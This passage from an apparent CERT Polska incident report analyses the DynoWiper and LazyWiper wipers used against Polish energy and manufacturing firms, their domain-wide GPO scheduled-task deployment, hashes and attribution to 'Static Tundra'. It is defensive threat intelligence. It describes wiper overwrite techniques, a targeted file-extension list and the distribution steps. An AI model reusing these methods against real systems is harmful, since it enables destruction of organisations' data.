            than 4096. These offsets are then overwritten with pseudorandom byte se‑
            quences. It should be noted that overwriting only a limited number of pseudor‑
            andom offsets significantly accelerates the file‑corruption process compared
            to overwriting the entire file. The program also modifies file permission at‑
            tributes using SetFileAttributesEx with the FILE_ATTRIBUTE_NORMAL
            parameter.

            ENERGY SECTOR INCIDENT REPORT – 29 DECEMBER                                     31
      The CreateException function contains a characteristic Unicode string
“Error opening file:”, which is part of the error message used by the program in
 the event of issues encountered while writing to a file.
      After overwriting files using the WipeCorruptData method, the wiper
 deletes files using the WipeEraseData method. A modified disk traversal al‑
 gorithm is applied – this time, directories located in the root directory are not
 skipped, while the exclusion list from the first phase is still applied to subdirec‑
 tories. File deletion is performed using the DeleteFileW function.
      It is important to emphasize what the program does not contain:
•    A persistence mechanism, i.e. it does not attempt to execute after a sys‑
     tem reboot.
•    A way to communicate with any command‑and‑control (C2) server.
•    Any shell command invocations within the operating system.
•    It does not attempt to conceal its activity from antivirus software.

   A characteristic PDB path is present in all samples except dynacom_
update.exe:

    „C:\Users\vagrant\Documents\Visual Studio 2013\Projects\Source\
     Release\Source.pdb”.

     No additional publicly available samples with this indicator were identified.

LazyWiper

In the incident involving the manufacturing sector company, the destructive
attack was carried out using a PowerShell‑based wiper, referred to by us as
LazyWiper.
      The script overwrites files on the system with pseudorandom 32‑byte se‑
quences, written at 16‑byte intervals. This results in approximately two‑thirds
of the file being overwritten, thereby rendering it unusable and irrecover‑
able. The overwriting process is implemented via a C# function named
WriteRandomBytes. This function differs from the rest of the script in terms of
structure, coding style, and indentation conventions. It also contains nonsen‑
sical comments that would likely not be written by a human developer. It ap‑
pears that this file‑corruption method was chosen because at first glance it was
intended to be faster than overwriting the entire file; however, due to the way
file operations are performed, it is in practice significantly slower. The function
was likely generated using an LLM model.

ENERGY SECTOR INCIDENT REPORT – 29 DECEMBER                                       32
FIG. 29    C# function used to overwrite files

                 The script includes a safeguard mechanism that terminates execution if it
            is run on a domain controller:

FIG. 30    Code fragment preventing execution on a domain controller

                The data‑overwriting function is executed for files with the following
            extensions:

               .rar, .tar.gz, .zip, .7z, .json, .bcp, .bak, .gho, .erf, .edb,
               .onepkg, .pst, .ldiff, .pcf, .pfx, .crt, .pcks, .key, .pcks12, .pcks7,
               .p7b, .pem, .rtf, .asd, .wbk, .xlk, .dit, .xlsx, .pcp, .old, .png,
               .odt, .doc, .cfe, .acd, .xsd, .vbm, .vhd, .vsdx, .vsd, .jpg, .prj,
               .nwf, .dll, .nwd, .sln, .log, .jpeg, .dt, .1cd, .cad, .ddf, .xls,
               .nwc, .dat, .xml, .doc, .docx, .adt, .proj, .img, .sql, .vib, .txt,
               .sta, .xdw, .epf, .bak, .vss, .cfl, .bkp, .dwg, .pdf, .ger, .exe

            ENERGY SECTOR INCIDENT REPORT – 29 DECEMBER                                 33
TABLE 2               Analyzed LazyWiper sample

Sha256                                                                              Filename

033cb31c081ff4292f82e528f5cb78a503816462daba8cc18a6c4531009602c2                    KB284726.ps1

                       Wipers Distribution Method

                       The malware used in the incident involving renewable energy farms was exe‑
                       cuted directly on the HMI machine. In contrast, in the CHP plant (DynoWiper)
                       and the manufacturing sector company (LazyWiper), the malware was distrib‑
                       uted within the Active Directory domain via a PowerShell script executed on
                       a domain controller.

FIG. 31               Initial fragment of the malware distribution script

                           The purpose of the script was to create a GPO‑based task. Two versions
                       were identified, differing only in the path to the executable file. The script op‑
                       erates as follows:
                       •   It creates a backup of the existing “Default Domain Policy” GPO.
                       •   It modifies the policy, changing (among other things):

                       ENERGY SECTOR INCIDENT REPORT – 29 DECEMBER                                    34
                           •   GPOGuid to a new value generated using [GUID]::NewGuid()
                           •   DisplayName to “Custom Domain Policy”
                           •   MachineVersionNumber to „262148”.

                       •   It defines a ScheduledTask that:
                           •   Executes with NT AUTHORITY\SYSTEM privileges and the
                               highest available RunLevel,
                           •   Launches the file previously uploaded by the attacker to a network
                               share,
                           •   Deletes itself using the command schtasks.exe /delete /TN
                               „Custom GPO Task” /F.

                       •   It then “restores” the modified backup, which results in the creation of the
                           task defined above.
                       •    Finally, it removes the files „C:\Windows\Temp\manifest.xml”,
                           „C:\Windows\Temp\{$backupId}\*”.

                       The script is very simple and does not exhibit many unique distinguishing
                       characteristics, aside from:
                       •   the policy name “Custom Domain Policy”,
                       •   the name of the created task “Custom GPO Task”,
                       •   the task filter GUID “79A87EBB-4DF6-4541-9530-CAD8BEE8A7AD”.

TABLE 3               Analyzed versions of the malware distribution script

Sha256                                                                          Filename

8759e79cf3341406564635f3f08b2f333b0547c444735dba54ea6fce8539cf15                dynacon_update.ps1

f4e9a3ddb83c53f5b7717af737ab0885abd2f1b89b2c676d3441a793f65ffaee                exp.ps1

                       ENERGY SECTOR INCIDENT REPORT – 29 DECEMBER                                   35
                                    Attribution

                                    CERT Polska analyzed the infrastructure used in the attack described in the
                                    chapter “Indicators of Compromise.” The analysis of the direct infrastructure
                                    showed that the attacker used, among other things, compromised VPS serv‑
                                    ers and compromised Cisco routers. Using commercial data sources, includ‑
                                    ing network flow monitoring, additional related compromised devices were
                                    also identified, showing almost identical characteristics to those used to car‑
                                    ry out the attack.
                                          CERT Polska compared the characteristics of these devices with public‑
                                    ly described types of anonymizing infrastructure used by APT groups. Based
                                    on the available information and in consultation with threat intelligence com‑
                                    panies regarding the reconstructed communication between the devices, it
                                    was determined that this communication largely overlaps with what was de‑
1 https://blog.talosintelligence.   scribed by Cisco1 and the FBI2, and is used by an activity cluster known pub‑
com/static-tundra/                  licly as “Static Tundra” (Cisco), “Berserk Bear” (CrowdStrike), “Ghost Blizzard”
                                    (Microsoft), and “Dragonfly” (Symantec). Public reports of this actor’s activi‑
2 https://www.ic3.gov/              ties indicate significant interest in the energy sector and the ability to attack in‑
PSA /2025/PSA250820                 dustrial devices, which aligns with the actions observed during the incident.
                                    However, this is the first publicly described destructive activity attributed to
                                    this cluster.
                                          Based on the collected data, CERT Polska concludes that the infrastruc‑
                                    ture used to obtain initial access, exfiltrate data, establish VPN tunnels for
                                    wiper malware deployment, and damage the server’s RAID array disks over‑
                                    laps with the “Static Tundra” infrastructure.
                                          CERT Polska also analyzed the malicious software used in the attack
                                    and compared it to malware historically used in similar attacks.

3 E.g. publicly available           •   The DynoWiper malware contains certain similarities to wiper-type tools3
sample:                                  associated with the activity cluster publicly known as “Sandworm” and
bfda142bc5c44913
eed9ef1cf2a8ad07                        “SeashellBlizzard”. Despite identifying commonalities in behavioral char‑
b7a71312a26e4c7c                         acteristics and overall architecture, the level of similarity is too low to at‑
519bf1a3fedeb6a0
                                         tribute DynoWiper to previously used wiper families.

                                    ENERGY SECTOR INCIDENT REPORT – 29 DECEMBER                                       36
                                •   The PowerShell script used to run DynoWiper on workstations uses the
                                    same technique as tools linked to the “Sandworm” cluster, previously
4 https://www.welivese‑             used to deploy wipers such as ArguePatch4 or RansomBoggs5, but its
curity.com/2022/05/20/              source code shares no similarities with the previously described tools.
sandworm-ukraine-new-ver‑
sion-arguepatch-malware-load‑
er/                             •   The LazyWiper script was likely generated largely by an LLM and does not
                                    contain distinctive features. For this reason, it cannot be used in attribution.
5 https://www.welivese‑
curity.com/2022/11/28/                Publicly available reports of this actor’s activities indicate that they have
ransomboggs-new-ransom‑
ware-ukraine/                   historically carried out destructive operations in Ukraine many times, includ‑
                                ing against entities in t

> ⚠️ 快照已截断（原文超长）
